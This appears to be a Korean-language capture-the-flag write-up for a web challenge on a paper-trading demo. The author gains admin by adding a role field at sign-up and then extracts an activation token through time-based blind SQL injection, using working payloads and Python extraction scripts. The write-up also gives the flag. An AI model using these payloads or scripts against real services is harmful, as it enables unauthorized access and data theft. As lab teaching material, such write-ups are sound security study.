# BYPASS CTF 2026-27 Quals - [Web] Paper Trail

| 분야 | 점수 | 풀이 |
|---|---|---|
| Web | 250 | 2026-12-26 16:21 KST |

### Description

> Vantage Markets is a small paper-trading demo -- sign up, buy and sell. Everything you can do in the UI, you can also do with a slightly different request.
>
> Somewhere past the login wall is a settings page that isn't meant for people like you.

<br>

### Analysis

`/settings.html`은 로그인 없이도 열리고, 소스를 보니 role이 `admin`이면 `/api/admin/flag`를 불러 보여준다.

일반 계정으로 로그인해서 바로 요청해보니 403이다.

화면의 가입 요청은 username, email, password만 보낸다. 여기에 `"role":"admin"`을 하나 더 넣어보았다.

```text
POST /api/register
{"username":"l2b18011","email":"l2b18011@example.com","password":"<password>","role":"admin"}
```

![role=admin으로 가입](img/11.png)

`Admin accounts require activation before first use.`라고 나오고, 로그인하면 `account not active`로 막힌다.

첫 화면의 스크립트를 보면 비활성 계정일때 `/api/activation-probe`에 `probe: '1=1'`을 보낸다.

SQL 조건문처럼 생겨서 `sleep(1.5)`를 넣어보니 본문은 같은데 응답만 늦어졌다. `pg_sleep`은 늦어지지 않으니 MySQL 계열인것 같다.

```text
POST /api/activation-probe
{"username":"lanc26582","probe":"1=(select 1 from (select sleep(1.5)) t)"}
```

![probe에 1=1을 보낸 응답](img/12.png)

![probe에 sleep을 넣은 응답](img/13.png)

<br>

### 삽질

가입할때 활성화 필드를 같이 넣거나 role의 모양을 바꿔보았다.

```text
POST /api/register
{"username":"l2c23689","email":"l2c23689@example.com","password":"<password>","role":"admin","active":true,"is_active":true,"isActive":true,"activated":true,"status":"active"}
{"username":"l2d9228","email":"l2d9228@example.com","password":"<password>","role":"ADMIN"}
{"username":"l2e26391","email":"l2e26391@example.com","password":"<password>","role":["admin"]}
```

필드를 넣은 계정은 그대로 `account not active`이고, `ADMIN`과 `["admin"]`은 그냥 `user`가 되었다.

probe로는 지연을 4단계로 나눠 한번에 2비트씩 읽어보았더니 테이블이 67개로 나왔다.

```sql
1=(select 1 from (select sleep(0.5*((ifnull((select count(*) from information_schema.tables where table_schema=database()),0)>>6)&3))) t)
```

`>>6`의 응답이 0.85초라 1로 읽은 것인데, 그냥 서버가 늦은 것이었다. 나중에 다시 보내보니 0.46초였다.

<br>

### Exploit

활성화 경로가 따로 있을것 같아 몇 개를 확인해보니 화면에 없는 `/api/activate`가 있었다.

username과 token을 요구한다. token은 어디서 구해야 하는가..

![activate가 요구하는 값](img/14.png)

한 비트씩 참/거짓만 묻는 방식으로 바꿨다. 응답이 빠르면 거짓이고, 느리면 한번 더 묻는다. `S`는 지연 시간(초)이다.

```python
S, BUDGET, T0 = 1.0, 62, time.time()
# ...
def send(probe):
    global conn
    if time.time() - T0 > BUDGET: raise Out
    body = json.dumps({'username': U, 'probe': probe})
    for a in range(2):
        if conn is None:
            conn = http.client.HTTPSConnection(HOST, PORT, timeout=8, context=ctx); conn.connect()
        t = time.perf_counter()
        try:
            conn.request('POST', '/api/activation-probe', body, {'Content-Type': 'application/json'})
            r = conn.getresponse(); d = r.read(); break
        except (http.client.RemoteDisconnected, ConnectionResetError, BrokenPipeError):
            conn = None
            if a: raise
    dt = time.perf_counter() - t
    # ...
    return dt
# ...
def ask(c):
    if c in cache: return cache[c]
    p = f'1=(select 1 from (select sleep(if(({c}),{S},0))) t)'
    dt = send(p)
    # a reply faster than S proves false; a slow one may be server lag, so true needs two slow replies
    v = dt >= S + 0.15 and send(p) >= S + 0.15
    cache[c] = v; json.dump(cache, open(CP, 'w'))
    return v
# ...
def num(e, bits):
    return sum(1 << i for i in range(bits) if ask(f'(({e})>>{i})&1'))
# ...
def text(e):
    n = num(f'select ifnull(length(({e})),0)', 7); s = ''
    print('  len', n, flush=True)
    try:
        for i in range(1, n + 1):
            s += chr(num(f'select ascii(substr(({e}),{i},1))', 7))
    finally:
        print('  so far:', repr(s), flush=True)
    return s
```

테이블은 `positions`, `stocks`, `users` 3개였고, `users`에 `activation_token`열이 있다.

직접 만든 admin 계정의 token 32자를 8자씩 읽고, 묶음마다 `=`로 비교해서 틀리면 다시 읽었다. `x`가 위의 스크립트이다.

```python
M = "from users where username='l2b18011'"
# ...
s = 0.7
def bit(c, sure):
    p = f'1=(select 1 from (select sleep(if(({c}),{s},0))) t)'
    v = x.send(p) >= s + 0.1
    return (v and x.send(p) >= s + 0.1) if sure else v
try:
    for b in range(0, 32, 8):
        for tr in range(3):
            if str(b) in parts: break
            w = ''
            for i in range(b + 1, b + 9):
                e = f'select conv(substr(activation_token,{i},1),16,10) {M}'
                w += '%x' % sum(1 << k for k in range(4) if bit(f'(({e})>>{k})&1', tr > 0))
            ok = bit(f"(select substr(activation_token,{b+1},8) {M})='{w}'", True)
            # ...
            if ok: parts[str(b)] = w; json.dump(parts, open(P, 'w'))
except x.Out:
    print('budget reached, rerun')
```

도중에 묶음이 자꾸 틀려서, 빠른 응답은 확실히 0이므로 1로 읽힌 비트만 다시 묻게 고쳤다.

```python
q = lambda c: x.send(f'1=(select 1 from (select sleep(if(({c}),{s},0))) t)') >= s + 0.1
def bit(i, k): return q(f'((select conv(substr(activation_token,{i},1),16,10) {M})>>{k})&1')
try:
    for b in range(0, 32, 8):
        for tr in range(3):
            if str(b) in parts: break
            w = bits.setdefault(str(b), [])
            for j in range(8):
                i = b + 1 + j
                if len(w) <= j: w.append('%x' % sum(1 << k for k in range(4) if bit(i, k)))
                elif w[0] != '' and not (tr == 0 and b != 8):
                    v = int(w[j], 16); w[j] = '%x' % sum(1 << k for k in range(4) if v >> k & 1 and bit(i, k))
            # ...
            t = ''.join(w); c = f"(select substr(activation_token,{b+1},8) {M})='{t}'"
            ok = q(c) and q(c)
            # ...
            if ok: parts[str(b)] = t; json.dump(parts, open(P, 'w'))
except x.Out:
    print('budget reached, rerun', bits)
```

읽은 token을 `/api/activate`에 보내고 로그인하니 role이 `admin`이다.

```text
POST /api/activate
{"username":"l2b18011","token":"<token>"}

POST /api/login
{"username":"l2b18011","password":"<password>"}

GET /api/me
GET /api/admin/flag
```

![플래그 응답](img/15.png)

같은 이름으로 두번 가입할수 없어 그림의 가입은 새 계정 `l2h22207`로 보냈다.

flag is

***bypass{f5b39799929fb13f268d5c13}***
